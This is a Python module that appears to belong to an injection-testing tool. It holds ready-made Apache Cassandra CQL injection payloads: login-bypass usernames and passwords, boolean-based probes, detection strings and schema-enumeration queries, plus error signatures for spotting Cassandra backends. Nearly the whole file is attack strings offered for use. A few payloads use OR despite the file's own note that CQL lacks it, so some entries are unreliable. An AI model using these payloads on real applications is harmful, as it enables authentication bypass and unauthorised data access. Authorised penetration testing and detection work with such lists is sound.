"""Apache Cassandra CQL injection payloads."""

from typing import List, Dict


class CassandraPayloads:
    """Cassandra CQL injection payloads and techniques.

    Note: Cassandra CQL has significant limitations compared to SQL:
    - No JOIN or UNION statements
    - No OR operator
    - No SLEEP() function for time-based attacks
    - No subqueries
    - Limited metadata extraction functions
    """

    # Cassandra login bypass payloads
    AUTH_BYPASS = [
        # ALLOW FILTERING bypass
        "admin' ALLOW FILTERING; %00",
        "admin'/*",
        "' ALLOW FILTERING; %00",
        "'/*",
        "admin' ALLOW FILTERING;--",
        "' ALLOW FILTERING;--",

        # Comment bypass
        "admin'-- ",
        "'-- ",
        "admin'#",
        "'#",
    ]

    # Cassandra password field payloads (used with comment bypass)
    PASSWORD_BYPASS = [
        "*/and pass>'",
        "*/AND pass>''",
        "' OR pass>'' ALLOW FILTERING;--",
        "any",  # When username uses comment to skip password check
    ]

    # Cassandra boolean-based payloads (limited)
    BOOLEAN_BASED = [
        {"true": "' AND pass>'' ALLOW FILTERING;--", "false": "' AND pass='impossible' ALLOW FILTERING;--"},
        {"true": " AND pass>'' ALLOW FILTERING;--", "false": " AND pass='impossible' ALLOW FILTERING;--"},
    ]

    # Cassandra information extraction (limited)
    INFO_QUERIES = {
        # These require direct CQL access, not typically injectable
        'keyspaces': "SELECT keyspace_name FROM system_schema.keyspaces",
        'tables': "SELECT table_name FROM system_schema.tables WHERE keyspace_name='{keyspace}'",
        'columns': "SELECT column_name FROM system_schema.columns WHERE keyspace_name='{keyspace}' AND table_name='{table}'",
    }

    # Cassandra detection payloads
    DETECTION = [
        "' ALLOW FILTERING;--",
        "' ALLOW FILTERING; %00",
        "admin' ALLOW FILTERING;--",
        "'/*",
    ]

    # Cassandra comment variations
    COMMENTS = [
        "/**/",
        "--",
        "%00",
    ]

    # Error messages indicating Cassandra
    ERROR_SIGNATURES = [
        "InvalidRequestException",
        "SyntaxException",
        "com.datastax.driver",
        "CassandraException",
        "NoHostAvailableException",
        "UnavailableException",
        "ReadTimeoutException",
        "WriteTimeoutException",
        "ALLOW FILTERING",
        "keyspace",
    ]

    @classmethod
    def get_login_bypass_pairs(cls) -> List[Dict[str, str]]:
        """Get username/password bypass combinations."""
        return [
            {"username": "admin' ALLOW FILTERING; %00", "password": "any"},
            {"username": "admin'/*", "password": "*/and pass>'"},
            {"username": "admin'--", "password": "any"},
            {"username": "' OR user>'admin' ALLOW FILTERING;--", "password": "any"},
        ]

    @classmethod
    def is_cassandra_error(cls, response: str) -> bool:
        """Check if response contains Cassandra error signatures."""
        response_lower = response.lower()
        return any(sig.lower() in response_lower for sig in cls.ERROR_SIGNATURES)
